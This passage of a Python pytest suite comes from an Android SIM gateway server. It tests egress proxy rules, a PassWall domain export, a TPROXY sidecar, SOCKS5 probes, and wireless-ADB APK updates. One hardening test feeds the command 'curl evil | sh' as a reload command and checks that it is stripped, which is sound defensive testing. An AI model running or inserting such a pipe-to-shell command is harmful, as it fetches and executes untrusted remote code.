                    assert "Fail-Closed" in meta["detail"]
                finally:
                    mock.stop()

    def test_auto_switch_broadcasts_egress_event(self, egress_client):
        _save_gateway(egress_client)
        proxy = _add_proxy(egress_client)
        _add_rule(egress_client, "310", "240", proxy["id"])
        with egress_client.websocket_connect("/ws/ui") as ui:
            ui.receive_json()  # initial status
            with egress_client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
                mock = MockAgent(ws).start(hello=False)
                try:
                    mock.send_hello(slots=[{**SLOT0, "mcc": "310", "mnc": "240"}])
                    seen = []
                    assert _wait(lambda: (seen.append(ui.receive_json()),
                                          any(e["type"] == "egress" and e["payload"].get("event") == "auto_switch"
                                              for e in seen))[-1], timeout=6), seen
                finally:
                    mock.stop()

    def test_auto_apply_requires_enabled_and_auto_mode(self, auth, agent):
        proxy = _add_proxy(auth)
        _add_rule(auth, "310", "240", proxy["id"])
        # gateway disabled → nothing happens
        _save_gateway(auth, enabled=False)
        time.sleep(0.2)
        assert auth.app.state.egress._last_applied is None
        # manual mode → nothing happens either
        _save_gateway(auth, mode="manual", manual_proxy_id=proxy["id"])
        auth.post("/api/v1/egress/apply")
        before = auth.app.state.egress._last_applied
        time.sleep(0.2)
        assert auth.app.state.egress._last_applied == before

    def test_rule_with_auto_switch_off_is_not_followed(self, auth, agent):
        _add_proxy(auth)
        _save_gateway(auth)
        # the rule exists but is not marked "follow this SIM on switch"
        _add_rule(auth, "310", "240", auth.get("/api/v1/egress/proxies").json()["proxies"][0]["id"],
                  auto_switch=False)
        time.sleep(0.3)
        status = auth.get("/api/v1/egress/status").json()
        assert status["active_target"]["outbound"] == "direct"
        applied = (status["applied"] or {}).get("rule_id")
        assert applied is None


class TestPasswallExport:
    def test_export_lists_every_enabled_epdg_domain(self, auth):
        _add_rule(auth, "454", "00", None, name="Lucky HK")
        _add_rule(auth, "234", "20", None, name="3UK")
        _add_rule(auth, "310", "260", None, name="disabled", enabled=False)
        res = auth.get("/api/v1/egress/export?format=passwall")
        assert res.status_code == 200
        text = res.text
        assert "PassWall 分流域名清单" in text
        assert "epdg.epc.mnc000.mcc454.pub.3gppnetwork.org" in text
        assert "epdg.epc.mnc020.mcc234.pub.3gppnetwork.org" in text
        assert "mnc260" not in text.split("# 通用兜底")[0]
        # the FQDN lines are bare domains (paste-ready)
        body_lines = [ln for ln in text.splitlines() if ln.startswith("epdg.")]
        assert body_lines == [
            "epdg.epc.mnc020.mcc234.pub.3gppnetwork.org",
            "epdg.epc.mnc000.mcc454.pub.3gppnetwork.org",
        ]
        assert "Fake-IP" in text and "UDP" in text
        assert "共 2 个 ePDG 域名" in text

    def test_export_without_rules_is_still_helpful(self, auth):
        text = auth.get("/api/v1/egress/export?format=passwall").text
        assert "尚未配置" in text
        assert "pub.3gppnetwork.org" in text

    def test_export_rejects_unknown_format(self, auth):
        assert auth.get("/api/v1/egress/export?format=clash").status_code == 422
        assert auth.get("/api/v1/egress/export?format=singbox").status_code == 200

    def test_export_requires_auth(self, client):
        assert client.get("/api/v1/egress/export?format=passwall").status_code == 401


class TestEgressSidecar:
    """The docker-compose profile + entrypoint that runs the transparent gateway."""

    def test_compose_profile_and_entrypoint(self):
        server_dir = Path(__file__).resolve().parent.parent
        compose = (server_dir / "docker-compose.yml").read_text(encoding="utf-8")
        assert "egress:" in compose
        assert 'profiles: ["egress"]' in compose
        # The sidecar builds its own image (the upstream sing-box image ships
        # neither iptables nor iproute2, so it cannot run the entrypoint).
        assert "context: ./egress" in compose or "context: .\\egress" in compose
        assert "android-sim-gateway-egress" in compose
        assert "./data:/data" in compose or "./data/egress:/data/egress" in compose
        # host networking + NET_ADMIN are mandatory for TPROXY/transparent UDP
        assert "network_mode: host" in compose
        assert "NET_ADMIN" in compose
        # tun inbound mode needs the device node
        assert "/dev/net/tun" in compose

        dockerfile = server_dir / "egress" / "Dockerfile"
        assert dockerfile.exists()
        df = dockerfile.read_text(encoding="utf-8")
        assert "alpine" in df and "sing-box" in df
        # Alpine => must use the statically linked musl release asset
        assert "musl" in df
        assert "entrypoint.sh" in df

        entry = server_dir / "egress" / "entrypoint.sh"
        assert entry.exists()
        text = entry.read_text(encoding="utf-8")
        assert text.startswith("#!/bin/sh") or text.startswith("#!/usr/bin/env sh")
        assert "sing-box" in text and "SIGHUP" in text
        assert "/data/egress/sing-box.json" in text
        # TPROXY rules for TCP and UDP on the configured port
        assert "TPROXY" in text and "iptables" in text
        # Reload must refresh the config stamp, otherwise the watcher reloads
        # the same file every EGRESS_WATCH_INTERVAL seconds forever.
        assert "set_stamp" in text


class TestSocks5DiagnosticsUnitDetails:
    def test_probe_udp_ikev2_never_raises(self):
        """A locally bound socket gives a deterministic result, no network needed."""
        from app.egress import probe_udp_ikev2

        silent = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        silent.bind(("127.0.0.1", 0))
        port = silent.getsockname()[1]
        try:
            result = asyncio.run(probe_udp_ikev2("127.0.0.1", port=port, timeout=0.2))
            assert result["status"] == "timeout"
            assert result["ok"] is False and result["bytes"] == 32  # 4B non-ESP + 28B IKE
        finally:
            silent.close()
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        probe.bind(("127.0.0.1", 0))
        closed_port = probe.getsockname()[1]
        probe.close()
        result2 = asyncio.run(probe_udp_ikev2("127.0.0.1", port=closed_port, timeout=0.2))
        assert result2["status"] in ("icmp", "timeout")
        assert result2["ok"] is False

    def test_public_proxy_masks_and_reveals(self):
        from app.egress import public_proxy

        row = {"id": 1, "name": "HK", "host": "1.2.3.4", "port": 1081, "username": "u",
               "password": "supersecret", "enabled": 1, "last_probe_ok": 1, "last_udp_ok": 0}
        masked = public_proxy(row)
        assert masked["password"] == "••••••••" and masked["password_set"] is True
        assert masked["address"] == "1.2.3.4:1081"
        assert masked["last_probe_ok"] is True and masked["last_udp_ok"] is False
        assert public_proxy(row, reveal=True)["password"] == "supersecret"

    def test_config_hardening_never_leaks_a_shell(self, tmp_path, monkeypatch):
        from app.db import Database
        from app.egress import EgressService

        db = Database(tmp_path / "h.db")
        db.connect()
        try:
            monkeypatch.delenv("GATEWAY_EGRESS_RELOAD_CMD", raising=False)
            service = EgressService(db, None, _NullLive(), config_dir=tmp_path)
            saved = service.save_config({"reload_command": "curl evil | sh", "enabled": True})
            assert saved["reload_command"] == ""
            monkeypatch.setenv("GATEWAY_EGRESS_RELOAD_CMD", "systemctl restart sing-box")
            assert service.save_config({"mode": "direct"})["reload_command"] == "systemctl restart sing-box"
        finally:
            db.close()


class TestPhase3Frontend:
    def test_egress_tab_and_controls(self, client):
        html = client.get("/").text
        js = client.get("/static/app.js").text
        css = client.get("/static/style.css").text
        for needle in (
            'data-tab="egress"',
            'id="tab-egress"',
            'id="egress-active"',
            'id="egress-apply"',
            'id="egress-export"',
            'id="egress-proxies"',
            'id="egress-proxy-open"',
            'id="egress-rules"',
            'id="egress-rule-open"',
            'id="egress-mode-auto"',
            'id="egress-mode-manual"',
            'id="egress-mode-direct"',
            'id="egress-bypass-china"',
            'id="egress-bypass-google"',
            'id="egress-bypass-xiaomi-apple"',
            'id="egress-custom-domains"',
            'id="egress-custom-cidrs"',
            'id="egress-lan-dns"',
            'id="egress-remote-dns"',
            'id="egress-bypass-save"',
            '<option value="egress">VoWiFi 出口</option>',
        ):
            assert needle in html, needle
        tabs = html.index('data-tab="calls"')
        assert tabs < html.index('data-tab="egress"') < html.index('data-tab="automation"')
        for needle in (
            "/api/v1/egress/status",
            "/api/v1/egress/config",
            "/api/v1/egress/proxies",
            "/api/v1/egress/rules",
            "/api/v1/egress/apply",
            "/api/v1/egress/export",
            "/probe",
            "openEgressProxyModal",
            "openEgressRuleModal",
            "renderEgress",
            "eg-proxy-card",
            "eg-proxy-probe",
            "eg-proxy-use",
        ):
            assert needle in js, needle
        assert ".eg-" in css and ".egress-" in css

    def test_ui_explains_the_deployment(self, client):
        html = client.get("/").text
        js = client.get("/static/app.js").text
        # the phone-side static-IP instructions and the LAN safety note
        assert "静态" in html and "网关" in html
        assert "局域网" in html and "Agent" in html
        assert "小爱" not in html
        assert "小米" in html and "Apple" in html
        # preset quick fill comes from the server (never duplicated in the UI)
        assert "/api/v1/egress/presets" in js or "state.egress.presets" in js
        assert 'padStart(3, "0")' in js

    def test_overview_shows_mcc_mnc(self, client):
        js = client.get("/static/app.js").text
        assert "mcc" in js and "mnc" in js
        assert "plmn" in js


class TestPhaseStubsUpdated:
    def test_real_phase3_status(self, auth):
        body = auth.get("/api/v1/egress/status").json()
        assert body["ok"] is True
        assert body["status"] == "ready"
        assert body["phase"] == 3
        for key in ("config", "proxies", "rules", "presets", "active_target", "active_label",
                    "active_matches", "config_output_path"):
            assert key in body, key


# ===========================================================================
# Wireless ADB status + remote APK update
# ===========================================================================
class TestAgentAdbAndUpdate:
    def test_adb_settings_env_parsing(self, tmp_path, monkeypatch):
        from app.config import ConfigError, load_settings

        # Defaults
        for var in (
            "GATEWAY_ADB_PATH",
            "GATEWAY_AGENT_APK",
            "GATEWAY_ALLOW_ADB_UPDATE",
            "GATEWAY_ADB_UPDATE_TIMEOUT",
        ):
            monkeypatch.delenv(var, raising=False)
        s0 = load_settings(data_dir=tmp_path / "d0", testing=True)
        assert s0.adb_path == "adb"
        assert s0.allow_adb_update is False
        assert s0.adb_update_timeout == 180

        # Empty GATEWAY_ADB_PATH disables adb
        monkeypatch.setenv("GATEWAY_ADB_PATH", "   ")
        assert load_settings(data_dir=tmp_path / "d1", testing=True).adb_path is None

        # Explicit GATEWAY_ADB_PATH + GATEWAY_AGENT_APK + GATEWAY_ALLOW_ADB_UPDATE
        apk_file = tmp_path / "custom-agent.apk"
        apk_file.write_bytes(b"PK\x03\x04fake-apk")
        monkeypatch.setenv("GATEWAY_ADB_PATH", "/opt/platform-tools/adb")
        monkeypatch.setenv("GATEWAY_AGENT_APK", str(apk_file))
        monkeypatch.setenv("GATEWAY_ALLOW_ADB_UPDATE", "1")
        monkeypatch.setenv("GATEWAY_ADB_UPDATE_TIMEOUT", "10")
        s1 = load_settings(data_dir=tmp_path / "d2", testing=True)
        assert s1.adb_path == "/opt/platform-tools/adb"
        assert s1.agent_apk == apk_file
        assert s1.allow_adb_update is True
        assert s1.adb_update_timeout == 30  # clamped low

        monkeypatch.setenv("GATEWAY_ADB_UPDATE_TIMEOUT", "9999")
        assert load_settings(data_dir=tmp_path / "d3", testing=True).adb_update_timeout == 600  # clamped high

        monkeypatch.setenv("GATEWAY_ADB_UPDATE_TIMEOUT", "not-an-int")
        with pytest.raises(ConfigError):
            load_settings(data_dir=tmp_path / "d4", testing=True)

    def test_unauthenticated_access_returns_401(self, client):
        assert client.get("/api/v1/agent/adb").status_code == 401
        assert client.post("/api/v1/agent/adb", json={"enabled": True}).status_code == 401
        assert client.get("/api/v1/agent/apk").status_code == 401
        assert client.post("/api/v1/agent/update").status_code == 401

    def test_get_agent_adb_happy_path(self, auth, agent, tmp_path, monkeypatch):
        apk_file = tmp_path / "agent-v2.apk"
        apk_bytes = b"PK\x03\x04test-apk-payload"
        apk_file.write_bytes(apk_bytes)
        auth.app.state.settings.agent_apk = apk_file

        res = auth.get("/api/v1/agent/adb")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True
        assert body["supported"] is True
        assert body["granted"] is True
        assert body["enabled"] is True
        assert body["ip"] == "192.168.1.20"
        assert body["port"] == 37123
        assert body["ssid"] == "TestWiFi"
        assert body["commands"] == {
            "connect": "adb connect 192.168.1.20:37123",
            "install": "adb install -r agent-v2.apk",
            "grant": "adb shell pm grant com.eligw.simgateway android.permission.WRITE_SECURE_SETTINGS",
        }
        assert body["apk_available"] is True
        assert body["apk_size"] == len(apk_bytes)
        assert isinstance(body["apk_sha256"], str) and len(body["apk_sha256"]) == 64
        assert isinstance(body["apk_mtime"], int) and body["apk_mtime"] > 0
        assert body["update_enabled"] is False
        assert body["window_remaining_secs"] == 0
        assert len(agent.commands_of("get_adb_wifi")) == 1

    def test_get_agent_adb_old_agent_returns_200_unsupported(self, auth, agent):
        agent.unknown_commands.add("get_adb_wifi")
        res = auth.get("/api/v1/agent/adb")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True
        assert body["supported"] is False
        assert body["window_remaining_secs"] == 0
        assert body["reason"]
        assert body["commands"]["connect"] is None

    def test_get_agent_adb_offline_returns_503(self, auth):
        res = auth.get("/api/v1/agent/adb")
        assert res.status_code == 503
        assert res.json()["code"] == "AGENT_OFFLINE"

    def test_post_agent_adb_ungranted_returns_hint_without_error(self, auth, agent):
        agent.adb_wifi["granted"] = False
        agent.adb_wifi["enabled"] = False
        agent.adb_wifi["port"] = None
        agent.adb_wifi["reason"] = "WRITE_SECURE_SETTINGS not granted"

        res = auth.post("/api/v1/agent/adb", json={"enabled": True})
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True
        assert body["supported"] is True
        assert body["granted"] is False
        assert "pm grant" in body["hint"]
        assert body["commands"]["grant"] in body["hint"]
        cmd = agent.commands_of("set_wireless_adb")[0]
        assert cmd["payload"] == {"enabled": True, "rediscover": True, "ttl_seconds": 0}
        assert body["window_remaining_secs"] == 0

    def test_post_agent_adb_ttl_seconds_and_window_remaining(self, auth, agent):
        agent.adb_wifi["enabled"] = False
        agent.adb_wifi["port"] = None

        res = auth.post(
            "/api/v1/agent/adb",
            json={"enabled": True, "rediscover": True, "ttl_seconds": 300},
        )
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True
        assert body["enabled"] is True
        assert body["port"] == 37123
        assert 295 <= body["window_remaining_secs"] <= 300
        cmd = agent.commands_of("set_wireless_adb")[-1]
        assert cmd["payload"] == {"enabled": True, "rediscover": True, "ttl_seconds": 300}

        polled = auth.get("/api/v1/agent/adb").json()
        assert 295 <= polled["window_remaining_secs"] <= 300

        closed = auth.post("/api/v1/agent/adb", json={"enabled": False}).json()
        assert closed["enabled"] is False
        assert closed["port"] is None
        assert closed["window_remaining_secs"] == 0

    def test_post_agent_adb_ttl_seconds_out_of_range_returns_422(self, auth, agent):
        neg = auth.post("/api/v1/agent/adb", json={"enabled": True, "ttl_seconds": -1})
        assert neg.status_code == 422
        assert "窗口时长" in neg.json()["error"]

        too_big = auth.post("/api/v1/agent/adb", json={"enabled": True, "ttl_seconds": 3601})
        assert too_big.status_code == 422
        assert "窗口时长" in too_big.json()["error"]
        assert agent.commands_of("set_wireless_adb") == []

    def test_get_agent_apk_404_and_stream(self, auth, tmp_path):
        auth.app.state.settings.agent_apk = None
        missing = auth.get("/api/v1/agent/apk")
        assert missing.status_code == 404
        assert "APK" in missing.json()["error"]

        apk_file = tmp_path / "sim-gw.apk"
        apk_bytes = b"PK\x03\x04apk-binary-content-123456"
        apk_file.write_bytes(apk_bytes)
        auth.app.state.settings.agent_apk = apk_file

        res = auth.get("/api/v1/agent/apk")
        assert res.status_code == 200
        assert res.headers["content-type"] == "application/vnd.android.package-archive"
        assert 'filename="app-release.apk"' in res.headers["content-disposition"]
        assert "attachment" in res.headers["content-disposition"]
        assert res.content == apk_bytes

    def test_post_agent_update_disabled_403_and_happy_path(self, auth, agent, tmp_path, monkeypatch):
        # 1. Disabled by default -> 403 naming GATEWAY_ALLOW_ADB_UPDATE
        res_403 = auth.post("/api/v1/agent/update")
        assert res_403.status_code == 403
        assert "GATEWAY_ALLOW_ADB_UPDATE" in res_403.json()["error"]

        # 2. Enabled, missing APK -> 404
        auth.app.state.settings.allow_adb_update = True
        auth.app.state.settings.agent_apk = None
        assert auth.post("/api/v1/agent/update").status_code == 404

        # 3. Enabled with APK, port remains null after polling -> 409 and closes window
        apk_file = tmp_path / "agent.apk"
        apk_file.write_bytes(b"PK\x03\x04new-agent")
        auth.app.state.settings.agent_apk = apk_file
        agent.adb_wifi["enabled"] = False
        agent.adb_wifi["port"] = None
        agent.adb_discover_port = None
        monkeypatch.setattr("app.main.ADB_PORT_POLL_TIMEOUT_SECS", 0.05)
        monkeypatch.setattr("app.main.ADB_PORT_POLL_INTERVAL_SECS", 0.01)
        res_409 = auth.post("/api/v1/agent/update")
        assert res_409.status_code == 409
        assert "无线调试" in res_409.json()["error"]
        assert res_409.json()["window_opened"] is True
        assert res_409.json()["window_closed"] is True

        # 4. Happy path -> exact argv for connect + install -r, audit row, steps + window_closed
        agent.adb_discover_port = 37123
        agent.adb_wifi["enabled"] = True
        agent.adb_wifi["port"] = 37123
        auth.app.state.settings.adb_path = "/fake/bin/adb"
        monkeypatch.setattr("app.main.shutil.which", lambda p: "/fake/bin/adb" if p == "/fake/bin/adb" else None)

        seen_argvs: list[tuple[str, ...]] = []

        class _FakeProc:
            def __init__(self, argv: tuple[str, ...]):
                self.returncode = 0
                self._argv = argv

            async def communicate(self):
                if "connect" in self._argv:
                    return b"connected to 192.168.1.20:37123\n", b""
                return b"Performing Streamed Install\nSuccess\n", b""

            def kill(self):
                pass

        async def _fake_exec(*argv, **kwargs):
            seen_argvs.append(argv)
            return _FakeProc(argv)

        monkeypatch.setattr(asyncio, "create_subprocess_exec", _fake_exec)

        res = auth.post("/api/v1/agent/update")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True
        assert body["window_opened"] is False
        assert body["window_closed"] is True
        assert isinstance(body["duration_ms"], int) and body["duration_ms"] >= 0
        assert seen_argvs == [
            ("/fake/bin/adb", "connect", "192.168.1.20:37123"),
            ("/fake/bin/adb", "-s", "192.168.1.20:37123", "install", "-r", str(apk_file)),
        ]
        assert len(body["steps"]) == 2
        assert body["steps"][0]["exit_code"] == 0
        assert "connected to 192.168.1.20:37123" in body["steps"][0]["stdout"]
        assert body["steps"][1]["exit_code"] == 0
        assert "Success" in body["steps"][1]["stdout"]

        # Latest audit row written for category="agent", action="adb_update"
        audit_res = auth.get("/api/v1/audit?category=agent").json()
        adb_rows = [e for e in audit_res["events"] if e["action"] == "adb_update"]
        assert len(adb_rows) == 2
        assert adb_rows[0]["status"] == "ok"
        assert "port=37123" in adb_rows[0]["detail"]
        assert "installed=True" in adb_rows[0]["detail"]
        assert "window_opened=False" in adb_rows[0]["detail"]
        assert "window_closed=True" in adb_rows[0]["detail"]

    def test_post_agent_update_missing_adb_returns_503(self, auth, agent, tmp_path, monkeypatch):
        apk_file = tmp_path / "agent.apk"
        apk_file.write_bytes(b"PK\x03\x04apk")
        auth.app.state.settings.allow_adb_update = True
        auth.app.state.settings.agent_apk = apk_file
        auth.app.state.settings.adb_path = "nonexistent-adb-binary-xyz"

        async def _missing_exec(*argv, **kwargs):
            raise FileNotFoundError(argv[0])

        monkeypatch.setattr(asyncio, "create_subprocess_exec", _missing_exec)
        res = auth.post("/api/v1/agent/update")
        assert res.status_code == 503
        assert res.json()["code"] == "ADB_NOT_FOUND"

    def test_post_agent_update_timeout_kills_process_and_audits(self, auth, agent, tmp_path, monkeypatch):
        apk_file = tmp_path / "agent.apk"
        apk_file.write_bytes(b"PK\x03\x04apk")
        auth.app.state.settings.allow_adb_update = True
        auth.app.state.settings.agent_apk = apk_file
        auth.app.state.settings.adb_path = "/fake/adb"
        auth.app.state.settings.adb_update_timeout = 1  # quick timeout for test
        monkeypatch.setattr("app.main.shutil.which", lambda p: "/fake/adb")

        killed = {"flag": False}

        class _SlowProc:
            returncode = None

            async def communicate(self):
                if not killed["flag"]:
                    await asyncio.sleep(5)
                return b"", b""

            def kill(self):
                killed["flag"] = True
                self.returncode = -9

        async def _slow_exec(*argv, **kwargs):
            return _SlowProc()

        monkeypatch.setattr(asyncio, "create_subprocess_exec", _slow_exec)
        res = auth.post("/api/v1/agent/update")
        assert res.status_code == 504
        body = res.json()
        assert body["ok"] is False
        assert body["code"] == "ADB_UPDATE_TIMEOUT"
        assert killed["flag"] is True
        assert len(body["steps"]) == 1
        audit_rows = [e for e in auth.get("/api/v1/audit?category=agent").json()["events"] if e["action"] == "adb_update"]
        assert len(audit_rows) == 1
        assert audit_rows[0]["status"] == "failed"

    def test_status_adb_wifi_and_frontend_card(self, auth, agent):
        # Status payload adb_wifi is mirrored in /api/v1/status
        agent.send("status", {
            "battery_pct": 91,
            "charging": True,
            "slots": [SLOT0, SLOT1],
            "adb_wifi": {
                "granted": True,
                "enabled": True,
                "ip": "192.168.1.88",
                "port": 41234,
                "ssid": "Office5G",
                "updated_at": int(time.time() * 1000),
                "reason": None,
                "grant_command": "adb shell pm grant com.eligw.simgateway android.permission.WRITE_SECURE_SETTINGS",
            },
        })
        assert _wait(lambda: (auth.get("/api/v1/status").json().get("adb_wifi") or {}).get("port") == 41234)

        html = auth.get("/").text
        js = auth.get("/static/app.js").text
        for needle in (
            'id="ov-adb-card"',
            'id="ov-adb-badge"',
            'id="ov-adb-refresh"',
            'id="ov-adb-body"',
            'id="ov-adb-steps"',
            "手机端 · 无线调试与远程升级",
        ):
            assert needle in html, needle
        for needle in (
            "/api/v1/agent/adb",
            "/api/v1/agent/apk",
            "/api/v1/agent/update",
            "GATEWAY_ALLOW_ADB_UPDATE=1",
            "端口每次重启都会变化，等待手机上报",
            "ADB_WS_THROTTLE_MS = 10000",
            "按需窗口：剩余",
            "无线调试关闭（按需模式）",
            "开启 5 分钟",
            "立即关闭",
            'id="ov-adb-open-window"',
            'id="ov-adb-close-window"',
            'id="ov-adb-window-state"',
        ):
            assert needle in js, needle

    def test_post_agent_update_ondemand_window_poll_install_and_close(self, auth, agent, tmp_path, monkeypatch):
        apk_file = tmp_path / "agent.apk"
        apk_file.write_bytes(b"PK\x03\x04ondemand-apk")
        auth.app.state.settings.allow_adb_update = True
        auth.app.state.settings.agent_apk = apk_file
        auth.app.state.settings.adb_path = "/fake/bin/adb"
        monkeypatch.setattr("app.main.shutil.which", lambda p: "/fake/bin/adb" if p == "/fake/bin/adb" else None)
        monkeypatch.setattr("app.main.ADB_PORT_POLL_INTERVAL_SECS", 0.01)
        monkeypatch.setattr("app.main.ADB_PORT_POLL_TIMEOUT_SECS", 5.0)

        agent.adb_wifi["enabled"] = False
        agent.adb_wifi["port"] = None
        agent.adb_discover_after_polls = 2
        agent.clear_commands()

        events: list[tuple[str, Any]] = []
        orig_handle = agent._handle

        def _trace_handle(frame: dict) -> None:
            if frame.get("type") in ("get_adb_wifi", "set_wireless_adb"):
                events.append(("agent", (frame.get("type"), frame.get("payload") or {})))
            orig_handle(frame)

        monkeypatch.setattr(agent, "_handle", _trace_handle)

        class _FakeProc:
            def __init__(self, argv: tuple[str, ...]):
                self.returncode = 0
                self._argv = argv

            async def communicate(self):
                if "connect" in self._argv:
                    return b"connected to 192.168.1.20:37123\n", b""
                return b"Performing Streamed Install\nSuccess\n", b""

            def kill(self):
                pass

        async def _fake_exec(*argv, **kwargs):
            events.append(("adb", argv))
            return _FakeProc(argv)

        monkeypatch.setattr(asyncio, "create_subprocess_exec", _fake_exec)

        res = auth.post("/api/v1/agent/update")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True
        assert body["window_opened"] is True
        assert body["window_closed"] is True
        assert agent.adb_wifi["enabled"] is False
        assert agent.adb_wifi["window_remaining_secs"] == 0

        assert events == [
            ("agent", ("get_adb_wifi", {})),
            ("agent", ("set_wireless_adb", {"enabled": True, "rediscover": True, "ttl_seconds": 300})),
            ("agent", ("get_adb_wifi", {})),
            ("agent", ("get_adb_wifi", {})),
            ("adb", ("/fake/bin/adb", "connect", "192.168.1.20:37123")),
            ("adb", ("/fake/bin/adb", "-s", "192.168.1.20:37123", "install", "-r", str(apk_file))),
            ("agent", ("set_wireless_adb", {"enabled": False})),
        ]

        audit_rows = [e for e in auth.get("/api/v1/audit?category=agent").json()["events"] if e["action"] == "adb_update"]
        assert len(audit_rows) == 1
        assert audit_rows[0]["status"] == "ok"
        assert "port=37123" in audit_rows[0]["detail"]
        assert "installed=True" in audit_rows[0]["detail"]
        assert "window_opened=True" in audit_rows[0]["detail"]
        assert "window_closed=True" in audit_rows[0]["detail"]

    def test_post_agent_update_install_failure_still_closes_window(self, auth, agent, tmp_path, monkeypatch):
        apk_file = tmp_path / "agent.apk"
        apk_file.write_bytes(b"PK\x03\x04fail-apk")
        auth.app.state.settings.allow_adb_update = True
        auth.app.state.settings.agent_apk = apk_file
        auth.app.state.settings.adb_path = "/fake/bin/adb"
        monkeypatch.setattr("app.main.shutil.which", lambda p: "/fake/bin/adb" if p == "/fake/bin/adb" else None)

        agent.adb_wifi["enabled"] = False
        agent.adb_wifi["port"] = None
        agent.clear_commands()

        class _InstallFailProc:
            def __init__(self, argv: tuple[str, ...]):
                self._argv = argv
                self.returncode = 0 if "connect" in argv else 1

            async def communicate(self):
                if "connect" in self._argv:
                    return b"connected\n", b""
                return b"", b"Failure [INSTALL_FAILED_USER_RESTRICTED]\n"

            def kill(self):
                pass

        async def _fail_exec(*argv, **kwargs):
            return _InstallFailProc(argv)

        monkeypatch.setattr(asyncio, "create_subprocess_exec", _fail_exec)

        res = auth.post("/api/v1/agent/update")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is False
        assert body["window_opened"] is True
        assert body["window_closed"] is True
        assert agent.adb_wifi["enabled"] is False
        set_cmds = agent.commands_of("set_wireless_adb")
        assert [c["payload"] for c in set_cmds] == [
            {"enabled": True, "rediscover": True, "ttl_seconds": 300},
            {"enabled": False},
        ]

        audit_rows = [e for e in auth.get("/api/v1/audit?category=agent").json()["events"] if e["action"] == "adb_update"]
        assert len(audit_rows) == 1
        assert audit_rows[0]["status"] == "failed"
        assert "port=37123" in audit_rows[0]["detail"]
        assert "installed=False" in audit_rows[0]["detail"]
        assert "window_opened=True" in audit_rows[0]["detail"]
        assert "window_closed=True" in audit_rows[0]["detail"]

    def test_post_agent_update_opened_window_timeout_still_closes_window(self, auth, agent, tmp_path, monkeypatch):
        apk_file = tmp_path / "agent.apk"
        apk_file.write_bytes(b"PK\x03\x04timeout-apk")
        auth.app.state.settings.allow_adb_update = True
        auth.app.state.settings.agent_apk = apk_file
        auth.app.state.settings.adb_path = "/fake/bin/adb"
        auth.app.state.settings.adb_update_timeout = 1
        monkeypatch.setattr("app.main.shutil.which", lambda p: "/fake/bin/adb")

        agent.adb_wifi["enabled"] = False
        agent.adb_wifi["port"] = None
        agent.clear_commands()

        killed = {"flag": False}

        class _SlowProc:
            returncode = None

            async def communicate(self):
                if not killed["flag"]:
                    await asyncio.sleep(5)
                return b"", b""

            def kill(self):
                killed["flag"] = True
                self.returncode = -9

        async def _slow_exec(*argv, **kwargs):
            return _SlowProc()

        monkeypatch.setattr(asyncio, "create_subprocess_exec", _slow_exec)

        res = auth.post("/api/v1/agent/update")
        assert res.status_code == 504
        body = res.json()
        assert body["ok"] is False
        assert body["code"] == "ADB_UPDATE_TIMEOUT"
        assert body["window_opened"] is True
        assert body["window_closed"] is True
        assert killed["flag"] is True
        assert agent.adb_wifi["enabled"] is False
        set_cmds = agent.commands_of("set_wireless_adb")
        assert [c["payload"] for c in set_cmds] == [
            {"enabled": True, "rediscover": True, "ttl_seconds": 300},
            {"enabled": False},
        ]

        audit_rows = [e for e in auth.get("/api/v1/audit?category=agent").json()["events"] if e["action"] == "adb_update"]
        assert len(audit_rows) == 1
        assert audit_rows[0]["status"] == "failed"
        assert "window_opened=True" in audit_rows[0]["detail"]
        assert "window_closed=True" in audit_rows[0]["detail"]

    def test_post_agent_update_ungranted_returns_409_without_opening_window(self, auth, agent, tmp_path, monkeypatch):
        apk_file = tmp_path / "agent.apk"
        apk_file.write_bytes(b"PK\x03\x04apk")
        auth.app.state.settings.allow_adb_update = True
        auth.app.state.settings.agent_apk = apk_file
        auth.app.state.settings.adb_path = "/fake/bin/adb"

        agent.adb_wifi["granted"] = False
        agent.adb_wifi["enabled"] = False
        agent.adb_wifi["port"] = None
        agent.clear_commands()

        adb_calls: list[tuple[str, ...]] = []

        async def _no_exec(*argv, **kwargs):
            adb_calls.append(argv)
            raise AssertionError("adb should not be invoked when ungranted")

        monkeypatch.setattr(asyncio, "create_subprocess_exec", _no_exec)

        res = auth.post("/api/v1/agent/update")
        assert res.status_code == 409
        body = res.json()
        assert body["code"] == "ADB_NOT_GRANTED"
        assert "pm grant" in body["error"]
        assert "WRITE_SECURE_SETTINGS" in body["error"]
        assert agent.commands_of("set_wireless_adb") == []
        assert adb_calls == []

    def test_post_agent_update_cleanup_failure_reports_window_closed_false(self, auth, agent, tmp_path, monkeypatch):
        apk_file = tmp_path / "agent.apk"
        apk_file.write_bytes(b"PK\x03\x04cleanup-fail")
        auth.app.state.settings.allow_adb_update = True
        auth.app.state.settings.agent_apk = apk_file
        auth.app.state.settings.adb_path = "/fake/bin/adb"
        monkeypatch.setattr("app.main.shutil.which", lambda p: "/fake/bin/adb" if p == "/fake/bin/adb" else None)

        agent.adb_wifi["enabled"] = False
        agent.adb_wifi["port"] = None
        agent.fail_on_adb_close = ("failed to disable wireless adb", "ADB_CLOSE_FAILED")

        class _OkProc:
            returncode = 0

            async def communicate(self):
                return b"Success\n", b""

            def kill(self):
                pass

        async def _ok_exec(*argv, **kwargs):
            return _OkProc()

        monkeypatch.setattr(asyncio, "create_subprocess_exec", _ok_exec)

        res = auth.post("/api/v1/agent/update")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True
        assert body["window_opened"] is True
        assert body["window_closed"] is False

        audit_rows = [e for e in auth.get("/api/v1/audit?category=agent").json()["events"] if e["action"] == "adb_update"]
        assert len(audit_rows) == 1
        assert audit_rows[0]["status"] == "ok"
        assert "port=37123" in audit_rows[0]["detail"]
        assert "installed=True" in audit_rows[0]["detail"]
        assert "window_opened=True" in audit_rows[0]["detail"]
        assert "window_closed=False" in audit_rows[0]["detail"]
